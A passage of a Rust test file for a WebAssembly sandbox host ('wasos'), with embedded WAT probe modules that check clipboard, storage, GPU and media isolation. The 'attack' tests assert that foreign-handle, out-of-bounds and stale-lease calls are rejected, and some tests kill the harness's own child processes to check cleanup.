                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (loop $drain
                        (if (i32.eq (call $poll (i32.const 0)) (i32.const 1))
                            (then br $drain)
                        )
                    )
                    ;; dt=1: write "copiado" + second read (must deny -9)
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (call $log_i32 (call $write (i32.const 1024) (i32.const 7)))
                            (call $log_i32 (call $read (i32.const 2048) (i32.const 64)))
                        )
                    )
                    ;; dt=2: read
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i32 (call $read (i32.const 2048) (i32.const 64)))
                        )
                    )
                    ;; dt=3: write invalid UTF-8
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i32 (call $write (i32.const 1040) (i32.const 2)))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_clip_gesture(use_process: bool) -> (Vec<String>, Vec<String>, Vec<String>) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let origin = VerifiedOrigin::https("clip.example", None).unwrap();
        let tab = host.open_tab(origin).unwrap();
        let s = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        host.activate_tab(tab).unwrap();
        host.host_set_clipboard("inicial").unwrap();
        let inst = host
            .spawn_abi_app(s, &clipboard_probe_wasm(), 4, 4)
            .unwrap();
        let click = vec![AbiEvent {
            kind: AbiEventKind::MouseDown,
            a: 1,
            b: 1,
            c: 0,
        }];
        let r1 = host
            .step_interactive_session_with_events(s, inst, surf, 1, 10, &click)
            .unwrap()
            .logs;
        assert_eq!(r1, vec!["7", "-9"]);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("copiado")
        );
        let r2 = host
            .step_interactive_session_with_events(s, inst, surf, 2, 20, &click)
            .unwrap()
            .logs;
        assert_eq!(r2, vec!["7"]);

        assert!(host.remove_input());
        let r3 = host
            .step_interactive_session_with_events(s, inst, surf, 2, 30, &click)
            .unwrap()
            .logs;
        assert_eq!(r3, vec!["-6"]);

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2, r3)
    }

    #[test]
    fn child_clipboard_gesture() {
        supervised("br06_clipboard::child_clipboard_gesture", || {
            let local = run_clip_gesture(false);
            let child = run_clip_gesture(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en clipboard");
        });
    }

    #[test]
    fn child_clipboard_replay_attack() {
        supervised("br06_clipboard::child_clipboard_replay_attack", || {
            let wasm = clipboard_probe_wasm();
            let click = vec![AbiEvent {
                kind: AbiEventKind::MouseDown,
                a: 1,
                b: 1,
                c: 0,
            }];
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                let origin = VerifiedOrigin::https("clip.example", None).unwrap();
                let tab = host.open_tab(origin).unwrap();
                let s = host.tab_session(tab).unwrap();
                let surf = host
                    .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                host.activate_tab(tab).unwrap();
                host.host_set_clipboard("seguro").unwrap();
                let inst = host.spawn_abi_app(s, &wasm, 4, 4).unwrap();

                // Sin gesto en turno siguiente -> -9
                let r_no_gesture = host
                    .step_interactive_session_with_events(s, inst, surf, 2, 10, &[])
                    .unwrap()
                    .logs;
                assert_eq!(r_no_gesture, vec!["-9"]);

                // UTF-8 inválido -> -3 y no altera portapapeles
                let r_bad_utf8 = host
                    .step_interactive_session_with_events(s, inst, surf, 3, 20, &click)
                    .unwrap()
                    .logs;
                assert_eq!(r_bad_utf8, vec!["-3"]);
                assert_eq!(
                    host.host_clipboard_text().unwrap().as_deref(),
                    Some("seguro")
                );

                // Diálogo del host activo -> -5
                host.enter_host_dialog().unwrap();
                let r_dialog = host
                    .step_interactive_session_with_events(s, inst, surf, 2, 30, &click)
                    .unwrap()
                    .logs;
                assert_eq!(r_dialog, vec!["-5"]);
                assert_eq!(
                    host.host_clipboard_text().unwrap().as_deref(),
                    Some("seguro")
                );

                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(all(feature = "storage", feature = "nav"))]
mod br09_storage {
    use super::*;
    use wasos_protocol::StorageLimits;

    fn storage_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "storage_get" (func $get (param i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "storage_set" (func $set (param i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "storage_delete" (func $del (param i32 i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "clave")
                (data (i32.const 1040) "valor")
                (data (i32.const 1060) "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef01")

                (func $log_i32 (param $v i32)
                    (local $neg i32)
                    (local $n i32)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i32.lt_s (local.get $v) (i32.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i32.sub (i32.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i32.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i32.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10))))
                                    (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    ;; dt=1: roundtrip ausente(-1) -> set vacío(0) -> get(0) -> set "valor"(0) -> get(5) -> del(1) -> get(-1)
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (call $log_i32 (call $get (i32.const 1024) (i32.const 5) (i32.const 2048) (i32.const 32)))
                            (call $log_i32 (call $set (i32.const 1024) (i32.const 5) (i32.const 1040) (i32.const 0)))
                            (call $log_i32 (call $get (i32.const 1024) (i32.const 5) (i32.const 2048) (i32.const 32)))
                            (call $log_i32 (call $set (i32.const 1024) (i32.const 5) (i32.const 1040) (i32.const 5)))
                            (call $log_i32 (call $get (i32.const 1024) (i32.const 5) (i32.const 2048) (i32.const 32)))
                            (call $log_i32 (call $del (i32.const 1024) (i32.const 5)))
                            (call $log_i32 (call $get (i32.const 1024) (i32.const 5) (i32.const 2048) (i32.const 32)))
                        )
                    )
                    ;; dt=2: OOB ptr (-3) + exceso de cuota (-4)
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i32 (call $get (i32.const 65530) (i32.const 16) (i32.const 2048) (i32.const 32)))
                            (call $log_i32 (call $set (i32.const 1024) (i32.const 5) (i32.const 1060) (i32.const 64)))
                        )
                    )
                    ;; dt=3: solo get (para verificar aislamiento de origen)
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i32 (call $get (i32.const 1024) (i32.const 5) (i32.const 2048) (i32.const 32)))
                        )
                    )
                    ;; dt=4: set "valor"
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (call $log_i32 (call $set (i32.const 1024) (i32.const 5) (i32.const 1040) (i32.const 5)))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_storage_roundtrip(use_process: bool) -> (Vec<String>, Vec<String>) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let origin = VerifiedOrigin::https("store.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let s = host.tab_session(tab).unwrap();
        host.host_navigate(s, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        let inst = host.spawn_abi_app(s, &storage_probe_wasm(), 4, 4).unwrap();
        let r1 = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs;
        assert_eq!(r1, vec!["-1", "0", "0", "0", "5", "1", "-1"]);

        assert!(host.remove_storage());
        let r2 = host.step_abi_app(s, inst, 3, 20, vec![]).unwrap().logs;
        assert_eq!(r2, vec!["-5"]);

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2)
    }

    #[test]
    fn child_storage_roundtrip() {
        supervised("br09_storage::child_storage_roundtrip", || {
            let local = run_storage_roundtrip(false);
            let child = run_storage_roundtrip(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en storage");
        });
    }

    #[test]
    fn child_storage_origin_oob_attack() {
        supervised("br09_storage::child_storage_origin_oob_attack", || {
            let wasm = storage_probe_wasm();
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                assert!(host.remove_storage());
                host.install_storage_with_limits(StorageLimits::new(8, 8, 32, 64, 128).unwrap())
                    .unwrap();

                let origin_a = VerifiedOrigin::https("a.store.example", None).unwrap();
                let tab_a = host.open_tab(origin_a.clone()).unwrap();
                let s_a = host.tab_session(tab_a).unwrap();
                host.host_navigate(s_a, origin_a, AppRoute::parse("/").unwrap())
                    .unwrap();
                let i_a = host.spawn_abi_app(s_a, &wasm, 4, 4).unwrap();

                let origin_b = VerifiedOrigin::https("b.store.example", None).unwrap();
                let tab_b = host.open_tab(origin_b.clone()).unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                host.host_navigate(s_b, origin_b, AppRoute::parse("/").unwrap())
                    .unwrap();
                let i_b = host.spawn_abi_app(s_b, &wasm, 4, 4).unwrap();

                assert_eq!(
                    host.step_abi_app(s_a, i_a, 4, 10, vec![]).unwrap().logs,
                    vec!["0"]
                );
                // Origen B no ve la clave escrita por A
                assert_eq!(
                    host.step_abi_app(s_b, i_b, 3, 20, vec![]).unwrap().logs,
                    vec!["-1"]
                );
                // Puntero fuera de rango (-3) y exceso de cuota (-4)
                assert_eq!(
                    host.step_abi_app(s_a, i_a, 2, 30, vec![]).unwrap().logs,
                    vec!["-3", "-4"]
                );

                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(feature = "gpu")]
mod br07_gpu {
    use super::*;

    fn gpu_probe_wasm() -> Vec<u8> {
        let wgsl = "struct Vertex { @builtin(position) pos: vec4f, @location(0) uv: vec2f } @vertex fn vs_main(@location(0) p: vec3f, @location(1) uv: vec3f) -> Vertex { return Vertex(vec4f(p, 1.), uv.xy); } @group(0) @binding(0) var base: texture_2d<f32>; @group(0) @binding(3) var smp: sampler; @fragment fn fs_main(v: Vertex) -> @location(0) vec4f { return textureSample(base, smp, v.uv); }";
        let wgsl_len = wgsl.len();
        let wgsl_data = wgsl;
        wat::parse_str(format!(
            r#"(module
                (import "wasos_v0" "gpu_create_buffer" (func $buf (param i32 i32) (result i32)))
                (import "wasos_v0" "gpu_write_buffer" (func $wbuf (param i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "gpu_create_texture" (func $tex (param i32 i32 i32) (result i32)))
                (import "wasos_v0" "gpu_write_texture" (func $wtex (param i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "gpu_create_shader" (func $sh (param i32 i32) (result i32)))
                (import "wasos_v0" "gpu_create_texture_pipeline" (func $tpipe (param i32 i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "gpu_submit" (func $sub (param i32 i32) (result i32)))
                (import "wasos_v0" "gpu_destroy" (func $del (param i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "{wgsl_data}")
                ;; Clear command: op=1 (u8) + r,g,b,a (f32 LE) = 17 bytes
                (data (i32.const 2048) "\01\00\00\80\3f\00\00\00\00\00\00\00\00\00\00\80\3f")
                ;; RGBA 2x2 pixel data (16 bytes)
                (data (i32.const 2100) "\ff\00\00\ff\00\ff\00\ff\00\00\ff\ff\ff\ff\ff\ff")

                (global $bh (mut i32) (i32.const 0))
                (global $th (mut i32) (i32.const 0))
                (global $sh (mut i32) (i32.const 0))
                (global $ph (mut i32) (i32.const 0))

                (func $log_i32 (param $v i32)
                    (local $neg i32)
                    (local $n i32)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i32.lt_s (local.get $v) (i32.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i32.sub (i32.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i32.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i32.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10))))
                                    (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $b i32)
                    (local $t i32)
                    (local $s i32)
                    (local $p i32)
                    ;; dt=1: create buffer, write, create tex, write, create shader, create tex pipeline, submit
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $b (call $buf (i32.const 1) (i32.const 64)))
                            (global.set $bh (local.get $b))
                            (call $log_i32 (call $wbuf (local.get $b) (i32.const 0) (i32.const 2100) (i32.const 16)))
                            (local.set $t (call $tex (i32.const 2) (i32.const 2) (i32.const 1)))
                            (global.set $th (local.get $t))
                            (call $log_i32 (call $wtex (local.get $t) (i32.const 8) (i32.const 2100) (i32.const 16)))
                            (local.set $s (call $sh (i32.const 1024) (i32.const {wgsl_len})))
                            (global.set $sh (local.get $s))
                            (i32.store (i32.const 2200) (local.get $t))
                            (local.set $p (call $tpipe (local.get $s) (i32.const 2) (i32.const 0) (i32.const 2200) (i32.const 1)))
                            (global.set $ph (local.get $p))
                            (call $log_i32 (i32.gt_s (local.get $p) (i32.const 0)))
                            (call $log_i32 (call $sub (i32.const 2048) (i32.const 17)))
                        )
                    )
                    ;; dt=2: destroy handles
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i32 (call $del (global.get $ph)))
                            (call $log_i32 (call $del (global.get $th)))
                            (call $log_i32 (call $del (global.get $sh)))
                            (call $log_i32 (call $del (global.get $bh)))
                        )
                    )
                    ;; dt=3: attack foreign handle (1) + invalid texture dims/stride
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i32 (call $wbuf (i32.const 1) (i32.const 0) (i32.const 2100) (i32.const 16)))
                            (call $log_i32 (call $del (i32.const 1)))
                            (call $log_i32 (call $tex (i32.const 0) (i32.const 2) (i32.const 0)))
                            (call $log_i32 (call $wtex (i32.const 1) (i32.const 1) (i32.const 2100) (i32.const 16)))
                        )
                    )
                    ;; dt=4: create buffer + trap
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (drop (call $buf (i32.const 1) (i32.const 64)))
                            unreachable
                        )
                    )
                    ;; dt=5: solo crear buffer
                    (if (i32.eq (local.get $dt) (i32.const 5))
                        (then
                            (call $log_i32 (i32.gt_s (call $buf (i32.const 1) (i32.const 64)) (i32.const 0)))
                        )
                    )
                )
            )"#
        ))
        .unwrap()
    }

    fn run_gpu_present(use_process: bool) -> (Vec<String>, Vec<String>, Vec<String>) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let origin = VerifiedOrigin::https("gpu.example", None).unwrap();
        let tab = host.open_tab(origin).unwrap();
        let s = host.tab_session(tab).unwrap();
        let inst = host.spawn_abi_app(s, &gpu_probe_wasm(), 4, 4).unwrap();

        let r1 = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs;
        assert_eq!(r1, vec!["0", "0", "1", "0"]);
        let st = host.gpu_stats().unwrap();
        assert!(st.active_buffers >= 1 && st.active_shaders >= 1 && st.active_pipelines >= 1);

        let r2 = host.step_abi_app(s, inst, 2, 20, vec![]).unwrap().logs;
        assert_eq!(r2, vec!["0", "0", "0", "0"]);
        let st2 = host.gpu_stats().unwrap();
        assert_eq!(st2.active_buffers, 0);
        assert_eq!(st2.active_shaders, 0);
        assert_eq!(st2.active_pipelines, 0);

        assert!(host.remove_gpu());
        let r3 = host.step_abi_app(s, inst, 5, 30, vec![]).unwrap().logs;
        assert_eq!(r3, vec!["0"]);

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2, r3)
    }

    #[test]
    fn child_gpu_texture_present() {
        supervised("br07_gpu::child_gpu_texture_present", || {
            let local = run_gpu_present(false);
            let child = run_gpu_present(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en gpu");
        });
    }

    #[test]
    fn child_gpu_foreign_handle_attack() {
        supervised("br07_gpu::child_gpu_foreign_handle_attack", || {
            let wasm = gpu_probe_wasm();
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                let tab_a = host
                    .open_tab(VerifiedOrigin::https("a.gpu.example", None).unwrap())
                    .unwrap();
                let s_a = host.tab_session(tab_a).unwrap();
                let i_a = host.spawn_abi_app(s_a, &wasm, 4, 4).unwrap();
                let tab_b = host
                    .open_tab(VerifiedOrigin::https("b.gpu.example", None).unwrap())
                    .unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                let i_b = host.spawn_abi_app(s_b, &wasm, 4, 4).unwrap();

                assert_eq!(
                    host.step_abi_app(s_a, i_a, 5, 10, vec![]).unwrap().logs,
                    vec!["1"]
                );
                let atk = host.step_abi_app(s_b, i_b, 3, 20, vec![]).unwrap().logs;
                assert!(
                    atk.iter().all(|c| c.starts_with('-')),
                    "todos los ataques GPU deben rechazarse: {atk:?}"
                );

                // Trap cleanup
                let surf_b = host
                    .create_tab_surface(tab_b, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                let mut slot_b = Some(i_b);
                assert_eq!(
                    host.step_tab_frame_isolated(s_b, &mut slot_b, surf_b, 4, 30, &[]),
                    Err(AbiError::ExecutionFailed)
                );
                assert!(slot_b.is_none());
                assert_eq!(host.gpu_stats().unwrap().active_buffers, 1);

                // SIGKILL cleanup
                if use_process {
                    let pid_a = host.abi_child_pid(s_a, i_a).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid_a.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s_a, i_a, 5, 40, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid_a);
                    assert_eq!(host.gpu_stats().unwrap().active_buffers, 0);
                    assert_eq!(host.gpu_stats().unwrap().total_vram_bytes, 0);
                }

                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(all(
    feature = "media",
    feature = "gpu",
    feature = "audio",
    feature = "fs",
    feature = "nav"
))]
mod br08_media {
    use super::*;
    use wasos_protocol::FileRights;

    fn media_probe_wasm(source_handle: u64) -> Vec<u8> {
        wat::parse_str(format!(
            r#"(module
                (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
                (import "wasos_v0" "fs_pick_open" (func $fs_open (param i32) (result i64)))
                (import "wasos_v0" "fs_close" (func $fs_close (param i64) (result i32)))
                (import "wasos_v0" "media_open" (func $m_open (param i64) (result i64)))
                (import "wasos_v0" "media_info" (func $m_info (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "media_set_paused" (func $m_pause (param i64 i32) (result i32)))
                (import "wasos_v0" "media_set_volume" (func $m_vol (param i64 i32) (result i32)))
                (import "wasos_v0" "media_poll_frame" (func $m_poll (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "media_release_frame" (func $m_rel (param i64 i64 i64) (result i32)))
                (import "wasos_v0" "media_close" (func $m_close (param i64) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (global $mh (mut i64) (i64.const 0))
                (global $ft (mut i64) (i64.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10)))))
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $h i64)
                    (local $rc i32)
                    (loop $drain
                        (if (i32.eq (call $poll (i32.const 0)) (i32.const 1))
                            (then br $drain)
                        )
                    )
                    ;; dt=1: open granted source, info, pause(1), vol(50), poll
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $h (call $m_open (i64.const {source_handle})))
                            (global.set $mh (local.get $h))
                            (call $log_i64 (i64.extend_i32_s (i64.gt_s (local.get $h) (i64.const 0))))
                            (call $log_i64 (i64.extend_i32_s (call $m_info (local.get $h) (i32.const 1024) (i32.const 128))))
                            (call $log_i64 (i64.extend_i32_s (call $m_pause (local.get $h) (i32.const 1))))
                            (call $log_i64 (i64.extend_i32_s (call $m_vol (local.get $h) (i32.const 50))))
                            (call $log_i64 (i64.extend_i32_s (call $m_poll (local.get $h) (i32.const 1280) (i32.const 128))))
                        )
                    )
                    ;; dt=2: close
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $m_close (global.get $mh))))
                        )
                    )
                    ;; dt=3: attack invalid release + foreign handle
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $m_rel (global.get $mh) (i64.const 99) (i64.const 99))))
                            (call $log_i64 (i64.extend_i32_s (call $m_info (i64.const 1) (i32.const 1024) (i32.const 128))))
                        )
                    )
                    ;; dt=4: fs_pick_open + media_open(token)
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (local.set $h (call $fs_open (i32.const 0)))
                            (local.set $rc (i32.wrap_i64 (call $m_open (local.get $h))))
                            (if (i32.gt_s (local.get $rc) (i32.const 0))
                                (then (global.set $ft (local.get $h)))
                            )
                            (call $log_i64 (i64.extend_i32_s (local.get $rc)))
                        )
                    )
                    ;; dt=5: fs_close(token) -> debe revocar playback asociado
                    (if (i32.eq (local.get $dt) (i32.const 5))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $fs_close (global.get $ft))))
                        )
                    )
                    ;; dt=6: open sin cierre (para probar SIGKILL / Unavailable)
                    (if (i32.eq (local.get $dt) (i32.const 6))
                        (then
                            (call $log_i64 (call $m_open (i64.const {source_handle})))
                        )
                    )
                )
            )"#
        ))
        .unwrap()
    }

    fn run_media_playback(use_process: bool) -> (Vec<String>, Vec<String>, Vec<String>) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let origin = VerifiedOrigin::https("media.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let s = host.tab_session(tab).unwrap();
        let e = host
            .host_navigate(s, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        let pb = host
            .media_playback_open(s, e.generation, 4, 4, None)
            .unwrap();
        let src = host.media_grant_source(s, e.generation, pb).unwrap();
        let inst = host.spawn_abi_app(s, &media_probe_wasm(src), 4, 4).unwrap();

        let r1 = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs;
        assert_eq!(r1[0..4], ["1", "0", "0", "0"]);
        let r2 = host.step_abi_app(s, inst, 2, 20, vec![]).unwrap().logs;
        assert_eq!(r2, vec!["0"]);

        assert!(host.remove_media());
        let r3 = host.step_abi_app(s, inst, 6, 30, vec![]).unwrap().logs;
        assert!(r3[0].parse::<i64>().unwrap() < 0);

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2, r3)
    }

    #[test]
    fn child_media_playback() {
        supervised("br08_media::child_media_playback", || {
            let local = run_media_playback(false);
            let child = run_media_playback(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en media");
        });
    }

    #[test]
    fn child_media_stale_lease_attack() {
        supervised("br08_media::child_media_stale_lease_attack", || {
            let dir = std::env::temp_dir().join(format!("wasos-br08-atk-{}", std::process::id()));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            fs::write(dir.join("clip.mp4"), b"dummy").unwrap();
            let click = vec![AbiEvent {
                kind: AbiEventKind::MouseDown,
                a: 1,
                b: 1,
                c: 0,
            }];

            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                let origin = VerifiedOrigin::https("media.example", None).unwrap();
                let tab = host.open_tab(origin.clone()).unwrap();
                let s = host.tab_session(tab).unwrap();
                let _surf = host
                    .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                host.activate_tab(tab).unwrap();
                let e = host
                    .host_navigate(s, origin, AppRoute::parse("/").unwrap())
                    .unwrap();
                let pb = host
                    .media_playback_open(s, e.generation, 4, 4, None)
                    .unwrap();
                let src = host.media_grant_source(s, e.generation, pb).unwrap();
                let wasm = media_probe_wasm(src);
                let inst = host.spawn_abi_app(s, &wasm, 4, 4).unwrap();

                // Lease inválido y handle ajeno rechazados
                let r_atk = host.step_abi_app(s, inst, 3, 10, vec![]).unwrap().logs;
                assert!(r_atk.iter().all(|c| c.starts_with('-')), "atk={r_atk:?}");

                // Cuota open_file (máx 4 slots por sesión) + revocación vía fs_close
                let tab_q = host
                    .open_tab(VerifiedOrigin::https("q.media.example", None).unwrap())
                    .unwrap();
                let s_q = host.tab_session(tab_q).unwrap();
                let surf_q = host
                    .create_tab_surface(tab_q, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                host.activate_tab(tab_q).unwrap();
                host.host_navigate(
                    s_q,
                    VerifiedOrigin::https("q.media.example", None).unwrap(),
                    AppRoute::parse("/").unwrap(),
                )
                .unwrap();
                let inst_q = host.spawn_abi_app(s_q, &wasm, 4, 4).unwrap();
                let mut open_rcs = Vec::new();
                for i in 0..5 {
                    host.queue_picked_file(s_q, &dir, "clip.mp4", FileRights::Read)
                        .unwrap();
                    let log = host
                        .step_interactive_session_with_events(
                            s_q,
                            inst_q,
                            surf_q,
                            4,
                            20 + i * 10,
                            &click,
                        )
                        .unwrap()
                        .logs;
                    open_rcs.push(log[0].parse::<i64>().unwrap());
                }
                assert!(open_rcs[0..4].iter().all(|&v| v > 0), "opens={open_rcs:?}");
                assert!(
                    open_rcs[4] < 0,
                    "5.ª apertura debe fallar por cuota: {open_rcs:?}"
                );

                // fs_close revoca el último FileHandle y su slot de media
                let before_slots = host.media_playback_stats().active_playbacks;
                let _ = host
                    .step_interactive_session_with_events(s_q, inst_q, surf_q, 5, 100, &[])
                    .unwrap();
                let after_slots = host.media_playback_stats().active_playbacks;
                assert!(
                    after_slots < before_slots,
                    "fs_close debe revocar playback: before={before_slots} after={after_slots}"
                );

                // SIGKILL en hijo con media_open activo cierra el handle sin panic
                if use_process {
                    let _ = host.step_abi_app(s, inst, 6, 110, vec![]).unwrap();
                    let pid = host.abi_child_pid(s, inst).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s, inst, 3, 120, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid);
                }

                host.shutdown();
                assert!(live_children().is_empty());
            }
            let _ = fs::remove_dir_all(&dir);
        });
    }
}

#[cfg(all(feature = "display", feature = "https", feature = "cache"))]
mod ui02_desktop_process {
    use super::*;

    #[test]
